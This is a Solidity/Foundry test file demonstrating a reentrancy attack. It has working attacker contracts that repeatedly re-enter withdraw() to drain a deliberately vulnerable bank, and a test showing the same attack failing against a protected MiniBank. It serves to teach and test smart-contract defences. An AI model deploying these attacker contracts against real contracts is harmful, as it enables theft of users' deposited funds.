// SPDX-License-Identifier: MIT
pragma solidity ^0.8.13;

import {Test} from "forge-std/Test.sol";
import {VulnerableBank} from "../src/VulnerableBank.sol";
import {MiniBank} from "../src/MiniBank.sol";

contract VulnerableBankAttacker {
    VulnerableBank public vulnerableBank;

    constructor(VulnerableBank _vulnerableBank) {
        vulnerableBank = _vulnerableBank;
    }

    receive() external payable {
        if (address(vulnerableBank).balance >= msg.value) {
            vulnerableBank.withdraw();
        }
    }

    function attack() external payable {
        vulnerableBank.deposit{value: msg.value}();
        vulnerableBank.withdraw();
    }
}

contract MiniBankAttacker {
    MiniBank public miniBank;

    constructor(MiniBank bank) {
        miniBank = bank;
    }

    receive() external payable {
        if (address(miniBank).balance >= msg.value) {
            miniBank.withdraw(msg.value);
        }
    }

    function attack() external payable {
        miniBank.deposit{value: msg.value}();
        miniBank.withdraw(msg.value);
    }
}

contract ReentrancyTest is Test {
    VulnerableBankAttacker public attacker;
    VulnerableBank vulnerableBank;
    address alice;
    address john;
    address attackerEOA;

    function setUp() public {
        alice = makeAddr("alice");
        john = makeAddr("john");
        vulnerableBank = new VulnerableBank();
        attacker = new VulnerableBankAttacker(vulnerableBank);
        attackerEOA = makeAddr("attackerEOA");
        vm.deal(attackerEOA, 1 ether);

        vm.deal(alice, 10 ether);
        vm.deal(john, 10 ether);

        vm.prank(alice);
        vulnerableBank.deposit{value: 5 ether}();
        vm.prank(john);
        vulnerableBank.deposit{value: 5 ether}();
    }

    function test_ReentrancyDrainsBank() public {
        vm.prank(attackerEOA);
        attacker.attack{value: 1 ether}();
        assertEq(address(attacker).balance, 11 ether);
        assertEq(address(vulnerableBank).balance, 0);
        assertEq(vulnerableBank.balanceOf(alice), 5 ether);
    }
}

contract MiniBankReentrancyTest is Test {
    MiniBankAttacker public miniBankAttacker;
    MiniBank miniBank;
    address alice;
    address john;
    address attackerEOA;

    function setUp() public {
        alice = makeAddr("alice");
        john = makeAddr("john");
        miniBank = new MiniBank();
        miniBankAttacker = new MiniBankAttacker(miniBank);
        attackerEOA = makeAddr("attackerEOA");
        vm.deal(attackerEOA, 1 ether);

        vm.deal(alice, 10 ether);
        vm.deal(john, 10 ether);

        vm.prank(alice);
        miniBank.deposit{value: 5 ether}();
        vm.prank(john);
        miniBank.deposit{value: 5 ether}();
    }

    function test_ReentrancyAgainstMiniBankFails() public {
        vm.expectRevert(abi.encodeWithSelector(MiniBank.FailedPayment.selector));
        vm.prank(attackerEOA);
        miniBankAttacker.attack{value: 1 ether}();
        assertEq(attackerEOA.balance, 1 ether);
        assertEq(address(miniBank).balance, 10 ether);
        assertEq(miniBank.balanceOf(alice), 5 ether);
        assertEq(miniBank.balanceOf(john), 5 ether);
        assertEq(address(miniBankAttacker).balance, 0 ether);
    }
}
